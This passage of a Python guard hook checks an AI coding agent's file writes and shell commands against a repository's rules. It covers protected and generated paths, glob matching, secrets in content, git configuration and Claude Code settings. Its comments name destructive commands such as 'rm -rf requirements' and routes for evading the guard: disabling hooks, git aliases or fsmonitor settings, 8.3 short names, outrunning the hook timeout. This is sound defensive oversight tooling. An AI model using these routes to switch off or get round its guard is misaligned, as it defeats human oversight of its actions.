            raise GitUnavailable(f"git did not answer ({type(error).__name__})") from error
        return done.stdout.strip() if done.returncode == 0 else None

    def stash_files(self, ref: str) -> list[str] | None:
        """The files a stash would write back, or None when git cannot say."""
        try:
            listed = self._git("stash", "show", "--include-untracked", "--name-only", ref)
            if listed is None:
                listed = self._git("stash", "show", "--name-only", ref)
        except GitUnavailable:
            return None
        return None if listed is None else [line for line in listed.splitlines() if line.strip()]

    def git_alias(self, name: str, cwd: str | None = None) -> str | None:
        """What `git <name>` expands to when the person's git config makes it an alias, else None (Book D140)."""
        return self._git("config", "--get", f"alias.{name}", cwd=cwd)

    def exists(self, rel: str) -> bool:
        return os.path.exists(os.path.join(self.root, rel))

    def tracked(self, rel: str) -> bool:
        """Whether git tracks `rel` (committed or staged): a file it does not is no snapshot."""
        return self._git("ls-files", "--error-unmatch", "--", rel) is not None

    def is_folder(self, rel: str) -> bool:
        return os.path.isdir(os.path.join(self.root, rel))

    def _in_time(self) -> None:
        """Raise TooSlowToJudge once this evaluation's glob work has run past GLOB_SECONDS."""
        started = self.__dict__.setdefault("_glob_started", time.monotonic())
        if time.monotonic() - started > GLOB_SECONDS:
            raise TooSlowToJudge(f"matching the globs took over {GLOB_SECONDS} seconds")

    def _walk(self, base: str) -> list[tuple[str, list[str], list[str]]]:
        """
        Every folder beneath `base` (from the root, itself included) with its child folders and files, build output
        and the tools' caches left out — walked once per evaluation and kept (each `**` glob walked the tree
        again, so 400 of them ran past the hook's time limit, and a hook past it does not block).
        """
        walks: dict[str, list[tuple[str, list[str], list[str]]]] = self.__dict__.setdefault("_walks", {})
        if base not in walks:
            found = []
            for folder, children, files in os.walk(os.path.join(self.root, base) if base else self.root):
                self._in_time()
                children[:] = [child for child in children if child.lower() not in UNWALKED_FOLDERS]
                here = os.path.relpath(folder, self.root).replace("\\", "/")
                found.append(("" if here == "." else here, list(children), files))
            walks[base] = found
        return walks[base]

    def _listing(self, base: str) -> list[str]:
        """The names in one folder (from the root), listed once per evaluation; none for a folder that is not one."""
        listings: dict[str, list[str]] = self.__dict__.setdefault("_names", {})
        if base not in listings:
            self._in_time()
            try:
                listings[base] = os.listdir(os.path.join(self.root, base))
            except (OSError, ValueError):
                listings[base] = []
        return listings[base]

    def holds(self, rel: str, name: str) -> bool:
        """Whether a file called `name` lies beneath `rel` (a folder, or a glob) — for a `**/<name>` rule path."""
        fixed = list(itertools.takewhile(lambda part: not any(char in part for char in "*?["),
                                         rel.rstrip("/").split("/")))
        for folder, _, files in self._walk("/".join(part for part in fixed if part not in ("", "."))):
            self._in_time()
            for file in files:
                if fnmatch.fnmatchcase(file.lower(), name.lower()):
                    found = posixpath.join(folder, file) if folder else file
                    if beneath(found, rel):
                        return True
        return False

    def matching(self, rel: str) -> list[str] | None:
        """
        The files the shell glob `rel` (from the root) matches now, segment by segment — `*` stays inside one
        folder, as the shell's does, and finds hidden names too, as PowerShell's does; `**` is any number of
        folders, none included, as bash's globstar reads it (it was read as one folder, so
        `src/**/<applied migration>` matched nothing). None past MAX_MATCHES: the caller then judges the glob
        by every rule path it could match.
        """
        found = [""]
        for part in rel.split("/"):
            following: list[str] = []
            for base in found:
                self._in_time()
                if part == "**":
                    following.append(base)
                    for here, children, _ in self._walk(base):
                        following += [here + "/" + child if here else child for child in children]
                        if len(following) > MAX_MATCHES:
                            return None
                    continue
                if not any(char in part for char in "*?["):
                    following.append(posixpath.join(base, part) if base else part)
                    continue
                following += [posixpath.join(base, name) if base else name for name in self._listing(base)
                              if fnmatch.fnmatchcase(name.lower(), part.replace("**", "*").lower())]
            if len(following) > MAX_MATCHES:
                return None
            found = list(dict.fromkeys(following))
        return [path for path in found if path and os.path.isfile(os.path.join(self.root, path))]

    def _base_listing(self, folder: str) -> set[str] | None:
        """
        Every file beneath `folder` on the base branch (or, without one, in the index), from one git call cached
        for this evaluation — asking git once per file a glob matched took seven seconds for the migrations.
        """
        cache: dict[str, set[str] | None] = self.__dict__.setdefault("_listings", {})
        if folder not in cache:
            base = rules().base_ref
            if "_has_base" not in self.__dict__:
                self.__dict__["_has_base"] = self._git("rev-parse", "--verify", "--quiet", base) is not None
            spec = ["--", folder] if folder else []
            listed = self._git("ls-tree", "-r", "-z", "--name-only", base, *spec) if self.__dict__["_has_base"] \
                else self._git("ls-files", "-z", *spec)
            cache[folder] = None if listed is None else {name for name in listed.split("\0") if name}
        return cache[folder]

    def on_base(self, rel: str) -> bool:
        """Whether the file already exists on the base branch (`base_ref` in factory.toml)."""
        listing = self._base_listing(posixpath.dirname(rel))
        if listing is None:
            # git answered but could not list: "not on base" would make an applied file editable.
            raise GitUnavailable(f"git could not list {rules().base_ref} to tell whether {rel} is applied")
        return rel in listing

    def current_branch(self, cwd: str | None = None) -> str | None:
        """
        The branch checked out at `cwd`; "HEAD" when detached; None only for a folder that does not exist. A git
        that cannot name it raises GitUnavailable: read as None, a commit on a protected branch would pass.
        symbolic-ref names the branch before its first commit too.
        """
        if cwd and not os.path.isdir(cwd):
            return None
        name = self._git("symbolic-ref", "--short", "-q", "HEAD", cwd=cwd)
        if name:
            return name
        if self._git("rev-parse", "--verify", "-q", "HEAD", cwd=cwd) is not None:
            return "HEAD"
        raise GitUnavailable("git could not name the checked-out branch")

    def upstream_branch(self, cwd: str | None = None) -> str | None:
        upstream = self._git("rev-parse", "--abbrev-ref", "--symbolic-full-name", "@{upstream}", cwd=cwd)
        return upstream.split("/", 1)[1] if upstream and "/" in upstream else upstream

    def other_repository(self, cwd: str | None) -> str | None:
        """
        The top folder of the git repository `cwd` is in, when it is not this one; otherwise None. This
        project's branch rules are about this project: a personal repository's `main` is not this one's.
        A worktree shares this repository's git folder, and a second clone shares its `origin`, so both
        are this repository and keep its rules. A folder the guard cannot name, or git cannot answer
        for, is treated as this repository.
        """
        if cwd is None or not self.knows(cwd):
            return None
        if same_folder(cwd, self.root):
            return None  # the project's own top folder: two git starts saved on every push and commit
        theirs = self._git("rev-parse", "--path-format=absolute", "--git-common-dir", cwd=cwd)
        ours = self._git("rev-parse", "--path-format=absolute", "--git-common-dir")
        if not theirs or not ours or same_folder(theirs, ours):
            return None
        origin = self._git("remote", "get-url", "origin", cwd=cwd)
        if origin and remote_identity(origin) == remote_identity(self._git("remote", "get-url", "origin") or ""):
            return None
        return self._git("rev-parse", "--show-toplevel", cwd=cwd)


def remote_identity(url: str) -> str:
    """
    A remote URL as host and path, so one repository written two ways is one: SSH or HTTPS, a
    user name, a trailing `.git` or slash, and case all differ between clones of the same origin.
    """
    text = url.strip().lower().rstrip("/")
    text = text[:-4] if text.endswith(".git") else text
    scheme = re.match(r"^[a-z][a-z0-9+.-]*://", text)
    if scheme:
        host, _, path = text[scheme.end():].partition("/")
        host = host.rsplit("@", 1)[-1].split(":", 1)[0]  # a user name, then a port
    else:  # the scp form, git@host:workspace/repo
        host, _, path = text.partition(":")
        host = host.rsplit("@", 1)[-1]
    return f"{host}/{path.strip('/')}"


def same_folder(one: str, other: str) -> bool:
    return os.path.normcase(os.path.realpath(one)) == os.path.normcase(os.path.realpath(other))


# ---------------------------------------------------------------- paths

# `\\?\C:\x` and `\\.\C:\x` name C:\x; `\\?\UNC\host\share` names \\host\share (Book D126).
DEVICE_PREFIX = re.compile(r"^[\\/]{2}[?.][\\/](UNC[\\/])?", re.IGNORECASE)
# An 8.3 short name's tilde: `BOILER~1`, `PROGRA~2`.
SHORT_NAME = re.compile(r"~\d")


def long_names(path: str) -> str:
    """An absolute Windows path with its 8.3 short names written out (`~/BOILER~1/local.toml` named the private
    settings file unseen, Book D126): the folders that exist are resolved, the rest kept. Elsewhere, unchanged."""
    if os.name != "nt" or not SHORT_NAME.search(path) or not os.path.isabs(path):
        return path
    try:
        return os.path.realpath(path).replace("\\", "/")
    except (OSError, ValueError):
        return path


def to_native(path: str) -> str:
    """Git Bash writes D:\\x as /d/x; turn it back so relpath can compare it. A device prefix is dropped."""
    prefix = DEVICE_PREFIX.match(path)
    if prefix:
        path = ("//" if prefix.group(1) else "") + path[prefix.end():]
    if os.name == "nt":
        match = re.match(r"^/([a-zA-Z])(/|$)(.*)", path)
        if match:
            return f"{match.group(1).upper()}:/{match.group(3)}"
    return path


def relative_to_root(path: str, cwd: str, root: str) -> str | None:
    """The path relative to the repository root with forward slashes, or None outside it."""
    if not path:
        return None
    path = to_native(path.strip().strip("'\""))
    absolute = path if os.path.isabs(path) else os.path.join(cwd, path)
    try:
        # realpath: Windows names one folder two ways (a short 8.3 name like ALEXAN~1 and the full one), and
        # comparing them unresolved put a file inside the repository outside it — found by the kit's selftest.
        rel = os.path.relpath(os.path.realpath(absolute), os.path.realpath(root))
    except ValueError:
        return None
    rel = rel.replace("\\", "/")
    if rel == "." or rel.startswith("../") or rel == "..":
        return None
    return rel


def held_under(rel: str, patterns: Iterable[str], repo: Repo | None = None) -> str | None:
    """
    The first rule path a command acting on `rel` whole reaches, or None: a folder reaches every rule
    path beneath it (`rm -rf requirements` removes every snapshot), the root (".") reaches them all,
    and a glob reaches what it can match, segment by segment (`requirements/*`, `req*` and `*` reach
    the snapshots; `*.log` and `src/*/bin` do not). A `**/<name>` rule path could lie under any folder,
    so it is reached only where such a file is found (`rm -rf tests` reaches tests/CLAUDE.md;
    `rm -rf bin` reaches nothing).
    """
    if rel == ".":
        return next((str(pattern) for pattern in patterns), None)
    wanted = rel.rstrip("/").lower().split("/")
    globbed = any(char in rel for char in "*?[")
    for pattern in patterns:
        if str(pattern).startswith("**/"):
            if repo is not None and repo.holds(rel, str(pattern)[3:]):
                return str(pattern)
            continue
        parts = str(pattern).lower().split("/")
        if reaches(parts, wanted, globbed):
            return str(pattern)
    return None


# Folders a `**/<name>` search never looks in: build output and the tools' own caches.
UNWALKED_FOLDERS = frozenset({".git", "bin", "obj", "node_modules", "__pycache__", "graphify-out", ".factory"})


def meet(first: list[str], second: list[str]) -> bool:
    """
    Whether two paths, each split into segments and either holding wildcards, can name the same path: segment
    by segment, either side's wildcard matching the other's text, and a `**` segment on either side standing for
    any number of folders, none included — as bash's globstar and the rule paths read it.
    """
    first, second = [part.lower() for part in first], [part.lower() for part in second]
    seen: dict[tuple[int, int], bool] = {}

    def from_(i: int, j: int) -> bool:
        if (i, j) in seen:
            return seen[(i, j)]
        if i == len(first) and j == len(second):
            result = True
        elif i < len(first) and first[i] == "**":
            result = from_(i + 1, j) or (j < len(second) and from_(i, j + 1))
        elif j < len(second) and second[j] == "**":
            result = from_(i, j + 1) or (i < len(first) and from_(i + 1, j))
        elif i == len(first) or j == len(second):
            result = False
        else:
            result = (fnmatch.fnmatchcase(first[i], second[j]) or fnmatch.fnmatchcase(second[j], first[i])) \
                and from_(i + 1, j + 1)
        seen[(i, j)] = result
        return result

    return from_(0, 0)


def beneath(found: str, rel: str) -> bool:
    """Whether the file `found` lies inside `rel` — a folder, or a glob matched segment by segment — or is what the
    glob itself matches (`rm -rf tests/CLAUDE.m?`)."""
    wanted = rel.rstrip("/").split("/")
    return meet(wanted + ["**"], found.split("/")) if any(c in rel for c in "*?[") else \
        meet(wanted + ["*", "**"], found.split("/"))


def reaches(parts: list[str], wanted: list[str], globbed: bool) -> bool:
    """Whether the rule path `parts` lies beneath the path `wanted` — or, for a glob, is matched by it."""
    return meet(wanted + (["**"] if globbed else ["*", "**"]), parts)


def whole_target(target: str, cwd: str, root: str, pathspec: bool = False) -> str | None:
    """
    What a command acting on `target` whole reaches, relative to the root: "." for the root itself
    (`.` there, `:/`, its absolute path), and a glob kept as a glob under the folder it starts in
    (`requirements/*`, `src/*/bin`). None for an empty target, a git exclusion, or one outside the
    repository. `pathspec`: a git pathspec, whose `*` crosses `/` (`'*.md'` is every Markdown file in
    the tree), so a glob there is the whole folder it starts in; its magic (`:(top)`, `:(icase)`) is read.
    """
    text = target.strip().strip("'\"")
    if not text:
        return None
    if pathspec and text.startswith(":(") and ")" in text:
        magic, text = text[2:text.index(")")].lower(), text[text.index(")") + 1:]
        if "exclude" in magic.split(","):
            return None
        if "top" in magic.split(","):
            text = ":/" + text
    elif pathspec and text[:2] in (":!", ":^"):  # an exclusion restores nothing
        return None
    if text.startswith(":/"):  # git's root-relative pathspec
        text = os.path.join(root, text[2:])
    text = posixpath.normpath(to_native(text).replace("\\", "/"))  # `src/*/../../req*` is `req*`
    wildcard = next((index for index, char in enumerate(text) if char in "*?["), None)
    base, pattern = text, ""
    if wildcard is not None:
        cut = text.rfind("/", 0, wildcard)
        base, pattern = (text[:cut], text[cut + 1:]) if cut >= 0 else ("", text)
        if pathspec:
            pattern = ""
    path = base.rstrip("/") or "."
    absolute = path if os.path.isabs(path) else os.path.join(cwd, path)
    try:
        rel = os.path.relpath(os.path.realpath(absolute), os.path.realpath(root)).replace("\\", "/")
    except ValueError:
        return None
    if rel == ".." or rel.startswith("../"):
        return None
    return (pattern if rel == "." else f"{rel}/{pattern}") if pattern else rel


def taken_whole(rel: str, repo: Repo, r: "Rules") -> bool:
    """
    A single file under a read-only folder that a move or delete may take whole: a maintained file
    (/book:check-sources moves a tracker's current copy into its `backup/` before the new one lands, and
    check-protected-paths still fails a maintained file left deleted), or a file git does not track — a stray,
    never a snapshot. A folder, a glob or a committed snapshot is never taken.
    """
    if rel in ("", ".") or any(char in rel for char in "*?[") or repo.is_folder(rel):
        return False
    if matches(rel, r.read_only_maintained):
        return True
    return repo.exists(rel) and not repo.tracked(rel)


def path_findings(rel: str, repo: Repo, whole_folder: bool = False) -> list[Finding]:
    """
    The repository's own rules for one path. `whole_folder`: the command removes, moves or restores the
    path whole, so a folder is judged by the protected paths beneath it as well (`rm -rf requirements`,
    `git checkout <rev> -- .claude`), not only by its own name.
    """
    r = rules()

    def under(patterns: Iterable[str]) -> str | None:
        return held_under(rel, patterns, repo) if whole_folder else None

    if rel == "." and not whole_folder:
        return []
    if not whole_folder and any(char in rel for char in "*?["):
        return glob_findings(rel, repo)

    if not (whole_folder and taken_whole(rel, repo, r)) and (
            (matches(rel, r.read_only) and not matches(rel, r.read_only_maintained) and repo.exists(rel))
            or under(r.read_only)):
        return [Finding("read-only", DENY, f"{rel} {r.read_only_reason}", rel)]
    if matches(rel, r.never_by_hand) or under(r.never_by_hand):
        return [Finding("never-by-hand", DENY, f"{rel} {r.never_by_hand_reason}", rel)]
    if (matches(rel, r.applied) and repo.on_base(rel)) or under(r.applied):
        return [Finding("applied-file", DENY, f"{rel} {r.applied_reason}", rel)]
    generator = next((command for path, command in r.generated.items() if rel.lower() == path.lower()), None)
    inside = under(r.generated)
    if generator or inside:
        return [Finding(
            "generated-file", DENY,
            f"{inside or rel} is generated. Regenerate it with `{generator or r.generated[inside]}`; never hand-edit it.",
            rel)]
    if (matches(rel, r.ask) or under(r.ask)) and not matches(rel, r.ask_except) and "__pycache__" not in rel.lower():
        return [Finding(
            "guard-integrity", ASK,
            f"{rel} steers the AI (the guard, the tools, the checks, git hooks, CI, the instructions or skills). "
            "A person confirms every change to it.", rel)]
    return []


# Past this many files a glob is judged by every rule path it could match, not file by file: asking git
# about each would outrun the hook's time limit.
MAX_MATCHES = 1000
# The seconds one evaluation may spend matching globs against the tree. Claude Code's hook time limit is 30
# seconds and a hook past it does not block, so past this the guard refuses (`hidden-command`) rather than run on.
GLOB_SECONDS = 10


def could_match(rel: str, pattern: str) -> bool:
    """Whether the glob `rel` and the rule path `pattern` can name the same file: segment by segment, either
    side's wildcard matching the other's text, and a `**` on either side holding any number of folders."""
    return meet(rel.split("/"), pattern.split("/"))


def glob_findings(rel: str, repo: Repo, unknown: bool = False) -> list[Finding]:
    """
    A write to a glob (`sed -i x Migrations/2026*.cs`, `cp x requirements/fsd/*V16.pdf`) writes whatever it
    matches, so it gets the strictest finding any match would get. Each file it matches now is judged as
    written by name — the read-only and applied-file rules hold only for files that exist — and the rules
    that hold for any file (never by hand, generated, steering the AI) also for every rule path it could
    match. A `**/<name>` rule path is found only among the matches. Past MAX_MATCHES, and for `unknown` (a
    name part of which is built when it runs, `out-$(date +%s).txt`), every rule path it could match counts,
    `**/<name>` ones included.
    """
    r = rules()
    found = None if unknown else repo.matching(rel)
    findings = [finding for match in found or [] for finding in path_findings(match, repo)]

    def reached(patterns: Iterable[str]) -> str | None:
        return next((str(p) for p in patterns
                     if (found is None or not str(p).startswith("**/")) and could_match(rel, str(p))), None)

    if found is None:  # too many to judge one by one: every rule path it could match counts
        if reached(r.read_only):
            findings.append(Finding("read-only", DENY, f"{rel} {r.read_only_reason}", rel))
        if reached(r.applied):
            findings.append(Finding("applied-file", DENY, f"{rel} {r.applied_reason}", rel))
    if reached(r.never_by_hand):
        findings.append(Finding("never-by-hand", DENY, f"{rel} {r.never_by_hand_reason}", rel))
    generated = reached(r.generated)
    if generated:
        findings.append(Finding(
            "generated-file", DENY,
            f"{rel} can match {generated}, which is generated. Regenerate it with `{r.generated[generated]}`; "
            "never hand-edit it.", rel))
    if reached(r.ask) and "__pycache__" not in rel.lower():
        findings.append(Finding(
            "guard-integrity", ASK,
            f"{rel} can match a file that steers the AI (the guard, the tools, the checks, git hooks, CI, the "
            "instructions or skills). A person confirms every change to it.", rel))
    # Every rule the strictest level holds, once each — not the first finding met, which depended on the
    # order the filesystem listed the folder: CI's Linux named the snapshot first, Windows the migration.
    strictest = [finding for finding in findings if finding.level == DENY] or findings
    return list({finding.rule: finding for finding in reversed(strictest)}.values())[::-1]


# ---------------------------------------------------------------- content

def secret_findings(rel: str | None, text: str) -> list[Finding]:
    findings = [
        Finding("secret-in-content", DENY,
                f"The content being written holds what looks like {label}. Secrets come from user "
                "secrets, the server's .env or Key Vault — never a file.", rel)
        for label, pattern in SECRET_PATTERNS if pattern.search(text)
    ]
    if rel and personal_home_path(text):
        findings.append(Finding(
            "personal-path-in-content", DENY,
            f"{rel}: the content holds a path inside someone's home folder, which names them and their machine. "
            "Write `~` or `<you>` instead (CLAUDE.md, Private settings).", rel))
    if rel and rules().appsettings_secrets and APPSETTINGS_NAME.search(rel) and not APPSETTINGS_EXEMPT.search(rel):
        for value in JWT_KEY_VALUE.findall(text):
            if not value.upper().startswith("REPLACE") and "not-a-secret" not in value:
                findings.append(Finding(
                    "appsettings-secret", DENY,
                    f"{rel}: Jwt:Key must start with REPLACE or say not-a-secret.", rel))
                break
        for value in CONNECTION_PASSWORD.findall(text):
            if value and value != "postgres" and not value.upper().startswith("REPLACE") and value[0] not in "${":
                findings.append(Finding(
                    "appsettings-secret", DENY,
                    f"{rel}: a connection-string Password must be postgres or a REPLACE placeholder.", rel))
                break
        for value in JSON_PASSWORD.findall(text):
            if value and not value.upper().startswith("REPLACE"):
                findings.append(Finding(
                    "appsettings-secret", DENY,
                    f"{rel}: a Password setting must be a REPLACE placeholder.", rel))
                break
    return findings


def written_text(tool: str, tool_input: dict) -> str:
    if tool == "Write":
        return str(tool_input.get("content", ""))
    if tool == "Edit":
        return str(tool_input.get("new_string", ""))
    if tool == "MultiEdit":
        return "\n".join(str(edit.get("new_string", "")) for edit in tool_input.get("edits", []) or [])
    if tool == "NotebookEdit":
        return str(tool_input.get("new_source", ""))
    return ""


def file_tool_findings(tool: str, tool_input: dict, cwd: str, repo: Repo) -> list[Finding]:
    target = tool_input.get("file_path") or tool_input.get("notebook_path") or ""
    rel = relative_to_root(str(target), cwd, repo.root)
    findings = path_findings(rel, repo) if rel else claude_settings_findings(str(target), cwd)
    return findings + git_config_file_findings(str(target), cwd) + secret_findings(rel, written_text(tool, tool_input))


# git's own configuration files: an `include.path`, an alias or a `core.fsmonitor` written there runs a
# command no later call shows.
GIT_CONFIG_FILE = re.compile(r"(^|/)(\.git/(config|config\.worktree|worktrees/[^/]+/config(\.worktree)?)|\.gitconfig|"
                             r"\.config/git/config)$", re.IGNORECASE)


def absolute_path(target: str, cwd: str) -> str:
    """`target` as an absolute path with forward slashes: `~`, `$HOME` and their kin expanded, `..` resolved."""
    text = to_native(expand_home(target.strip().strip("'\""))).replace("\\", "/")
    return long_names(posixpath.normpath(text if os.path.isabs(text) else posixpath.join(cwd.replace("\\", "/"), text)))


GATE_MARKER = re.compile(r"(^|/)\.git/(worktrees/[^/]+/)?(factory-review-verdict|factory-local-ci)$", re.IGNORECASE)
GATE_MARKER_FINDING = Finding(
    "gate-marker", DENY,
    "`book pr open` trusts .git/factory-review-verdict and .git/factory-local-ci. Only `book reviewed` (after "
    "/book:self-review) and devtools/checks/ci-local.sh write them: run those instead.", None)


def git_config_file_findings(target: str, cwd: str) -> list[Finding]:
    if not target.strip():
        return []
    absolute = absolute_path(target, cwd)
    if GATE_MARKER.search(absolute):
        return [GATE_MARKER_FINDING]
    if GIT_CONFIG_FILE.search(absolute):
        return [hidden("This writes git's own configuration, where an include, an alias or a command setting "
                       "would hide what later git commands run.")]
    return []


# Claude Code's own settings outside the repository. Any of them can switch the guard off for every
# session (`disableAllHooks`, a hook removed, an `env` that sets FACTORY_GUARD_MODE), so a person
# confirms every change. Inside the repository, `[guard] ask` covers .claude/settings*.json.
CLAUDE_SETTINGS = frozenset({"settings.json", "settings.local.json"})
CLAUDE_STATE = frozenset({".claude.json", "managed-settings.json"})
# What in the config folder steers every later session: its instructions, hooks, skills, agents, commands and
# plugins (Book D127). Its projects/ folder (memory, transcripts) is the session's own to write.
CLAUDE_STEERING = frozenset({"claude.md", "hooks", "skills", "agents", "commands", "plugins", "output-styles"})
CLAUDE_CONFIG_DIR_FORMS = ("$env:CLAUDE_CONFIG_DIR", "%CLAUDE_CONFIG_DIR%", "${CLAUDE_CONFIG_DIR}", "$CLAUDE_CONFIG_DIR")


def expand_known(text: str) -> str:
    """`text` with the home folder and $CLAUDE_CONFIG_DIR, in any shell's spelling, written out."""
    configured = os.environ.get("CLAUDE_CONFIG_DIR", "")
    text = text.strip().strip("'\"")
    for form in CLAUDE_CONFIG_DIR_FORMS:
        text = re.sub(re.escape(form), (configured or "~/.claude").replace("\\", "/"), text, flags=re.IGNORECASE)
    return to_native(expand_home(text)).replace("\\", "/")


def is_claude_settings(target: str, cwd: str, folder_too: bool = False) -> bool:
    """`~/.claude/settings.json`, `settings.local.json`, `~/.claude.json`, their $CLAUDE_CONFIG_DIR
    equivalents, and the machine's managed-settings.json. `folder_too`: the settings folder itself as
    well — what is copied, moved or linked into it, or removed with it, lands on its settings."""
    text = expand_known(target)
    if not text:
        return False
    if isinstance(cwd, UnknownCwd) and not os.path.isabs(text):
        # From a folder the guard cannot name, `settings.json` could be the one in ~/.claude.
        name = posixpath.basename(posixpath.normpath(text)).lower()
        return name in CLAUDE_SETTINGS or name in CLAUDE_STATE or (folder_too and name.startswith(".claude"))
    absolute = posixpath.normpath(text if os.path.isabs(text) else posixpath.join(cwd.replace("\\", "/"), text)).lower()
    name, folder = posixpath.basename(absolute), posixpath.dirname(absolute)
    if name in CLAUDE_STATE:
        return True
    configured = os.environ.get("CLAUDE_CONFIG_DIR", "")
    config_dir = posixpath.normpath(to_native(configured).replace("\\", "/")).lower() if configured else ""
    if folder_too and ((name.startswith(".claude") and not name.endswith(".json")) or absolute == config_dir):
        return True
    for top in {config_dir, normal_path("~/.claude").rstrip("/")} - {""}:
        if absolute.startswith(top + "/") and absolute[len(top) + 1:].split("/", 1)[0] in CLAUDE_STEERING:
            return True
    return name in CLAUDE_SETTINGS and (posixpath.basename(folder).startswith(".claude") or folder == config_dir)


def claude_settings_findings(target: str, cwd: str, folder_too: bool = False) -> list[Finding]:
    if not is_claude_settings(target, cwd, folder_too):
        return []
    return [Finding("claude-settings", ASK,
                    "This changes Claude Code's own settings, which can switch the guard off for every session. "
                    "A person confirms every change to them.", None)]


# ---------------------------------------------------------------- shell
#
# The guard reads a command the way bash or PowerShell will, or refuses it. Each stage below
# models one part of the shells' grammar; what a stage does not model it refuses as `hidden-command`
# rather than guess: a quote that never closes, bash's `$"…"`, a brace expansion, a `case` inside `$( )`.
#
#   split_heredocs       comments out, heredoc and here-string bodies out — quote-aware, line by line
#   lift_substitutions   every `$( … )`, backtick and process substitution out, each judged on its own
#   normalize            every quoted word rewritten in one form shlex reads as the shell does
#   tokenize             shlex, with no comment rule of its own

# A command longer than this is refused unread: judging it could outrun the hook's 30-second timeout.
MAX_COMMAND = 64 * 1024

# Characters a shell reads as text — quoted or escaped — that would otherwise be syntax: a quoted `;`
# separates nothing and a single-quoted `$` expands nothing. normalize() writes them as these stand-ins,
# so the words keep the difference; unmark() turns them back.
LITERAL = {char: chr(0xE000 + index) for index, char in enumerate("$;|&()<>")}
# Written before a `$` inside double quotes: what that variable holds stays one word, and is not globbed.
DQ = chr(0xE010)
UNLITERAL = str.maketrans({**{mark: char for char, mark in LITERAL.items()}, DQ: None})
# A glob character the shell reads as text (a quoted variable's value: `rm -rf "$X"` with `X='req*'`), and text
# built when it runs inside a write target, judged as a wildcard. Neither is ever turned back.
TEXT_GLOB = str.maketrans({"*": chr(0xE011), "?": chr(0xE012), "[": chr(0xE013)})
RUN_TIME = chr(0xE014)
GUARD_MARKS = frozenset({*LITERAL.values(), DQ, chr(0xE011), chr(0xE012), chr(0xE013), RUN_TIME})


def mark(char: str) -> str:
    return LITERAL.get(char, char)


def unmark(text: str) -> str:
    return text.translate(UNLITERAL)


# PowerShell reads typographic quotes as quotes and typographic dashes as `-`.
POWERSHELL_LOOKALIKES = str.maketrans({"‘": "'", "’": "'", "‚": "'", "‛": "'",
                                       "“": '"', "”": '"', "„": '"',
                                       "–": "-", "—": "-", "―": "-"})

HEREDOC_OPENER = re.compile(r"<<(-?)[ \t]*(\\?)(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\3")


class Unparsed(Exception):
    """The guard cannot tell where a command starts or ends; it refuses rather than guess."""


class Unclosed(Unparsed):
    """A quote, bracket, backtick or comment that never closes: the shell rejects the command and runs
    nothing, so a person may read it and decide. Any other Unparsed is a form that can hide what runs."""


class _Reading:
    """Where a reading of a command stands, carried from line to line: inside which quote, and inside
    which `$( … )`, backtick or `$(( … ))`."""

    def __init__(self) -> None:
        self.quote = ""  # "", "'", '"', "$'" (bash's ANSI-C quoting) or "<#" (a PowerShell block comment)
        self.depth = 0  # `(` open in the current context
        self.stack: list[tuple[str, int, str]] = []  # each enclosing context: its quote, its depth, its closer


def scan_line(line: str, reading: _Reading, powershell: bool) -> tuple[str, list[tuple[str, bool]], bool | None]:
    """
    One line of a command, read as the shell reads it: the line without its comments, the heredocs it
    opens (each terminator, and whether the body expands), and whether it opens a PowerShell here-string
    (and whether that expands). A `<<` or `#` inside quotes is text; one inside `$( … )` is not.
    """
    out: list[str] = []
    openers: list[tuple[str, bool]] = []
    escape = "`" if powershell else "\\"
    word_start = " \t;&|(){}" if powershell else " \t;&|()<>"
    index, size = 0, len(line)
    while index < size:
        char, quote = line[index], reading.quote
        if quote == "<#":
            end = line.find("#>", index)
            index = size if end < 0 else end + 2
            reading.quote = "" if end >= 0 else quote
            out.append(" ")
            continue
        if quote == "'":
            reading.quote = "" if char == "'" else quote
            out.append(char)
            index += 1
            continue
        if quote == "$'":
            if char == "\\":
                out.append(line[index:index + 2])
                index += 2
                continue
            reading.quote = "" if char == "'" else quote
            out.append(char)
            index += 1
            continue
        if char == escape:
            out.append(line[index:index + 2])
            index += 2
            continue
        closer = reading.stack[-1][2] if reading.stack else ""
        if quote == '"':
            if char == '"':
                reading.quote = ""
            elif char == "$" and line.startswith("(", index + 1):
                reading.stack.append((quote, reading.depth, ")"))
                reading.quote, reading.depth = "", 0
                out.append("$(")
                index += 2
                continue
            elif char == "`" and not powershell:
                reading.stack.append((quote, reading.depth, "`"))
                reading.quote, reading.depth = "", 0
            out.append(char)
            index += 1
            continue
        if char == "#" and (index == 0 or line[index - 1] in word_start) and not line.endswith("${", 0, index):
            break  # a comment, to the end of the line
        if powershell and line.startswith("<#", index):
            reading.quote = "<#"
            out.append(" ")
            index += 2
            continue
        if powershell and char == "@" and line[index + 1:index + 2] in ("'", '"') and not line[index + 2:].strip():
            out.append("''")  # the here-string's body is taken out; this word stands for it
            return "".join(out), openers, line[index + 1] == '"'
        if char == "'":
            reading.quote = "'"
        elif char == '"':
            reading.quote = '"'
        elif char == "$" and not powershell and line.startswith("'", index + 1):
            reading.quote = "$'"
            out.append("$'")
            index += 2
            continue
        elif not powershell and (line.startswith("$((", index) or (line.startswith("((", index) and closer != "))")):
            width = 3 if char == "$" else 2
            reading.stack.append((quote, reading.depth, "))"))
            reading.depth = 0
            out.append(line[index:index + width])
            index += width
            continue
        elif (char == "$" or (char in "<>" and not powershell)) and line.startswith("(", index + 1):
            reading.stack.append((quote, reading.depth, ")"))
            reading.depth = 0
            out.append(line[index:index + 2])
            index += 2
            continue
        elif char == "(":
            reading.depth += 1
        elif char == ")":
            if reading.depth:
                reading.depth -= 1
            elif closer == "))" and line.startswith("))", index):
                reading.quote, reading.depth, _ = reading.stack.pop()
                out.append("))")
                index += 2
                continue
            elif closer == ")":
                reading.quote, reading.depth, _ = reading.stack.pop()
        elif char == "`" and not powershell:
            if closer == "`":
                reading.quote, reading.depth, _ = reading.stack.pop()
            else:
                reading.stack.append((quote, reading.depth, "`"))
                reading.depth = 0
        elif not powershell and line.startswith("<<<", index):
            out.append("<<<")
            index += 3
            continue
        elif not powershell and line.startswith("<<", index) and closer != "))":
            opener = HEREDOC_OPENER.match(line, index)
            if opener:
                openers.append((opener.group(4), not (opener.group(2) or opener.group(3))))
                out.append(opener.group(0))
                index = opener.end()
                continue
        out.append(char)
        index += 1
    return "".join(out), openers, None


def split_heredocs(command: str, powershell: bool = False) -> tuple[str, str]:
    """
    Take out comments, and the bodies of heredocs and PowerShell here-strings: they are data — a commit
    message, a file's content — not commands. The line that opens one is kept, so `cat > file <<EOF` is
    still judged on its redirect. Returned beside it: the bodies the shell expands (an unquoted `<<EOF`, a
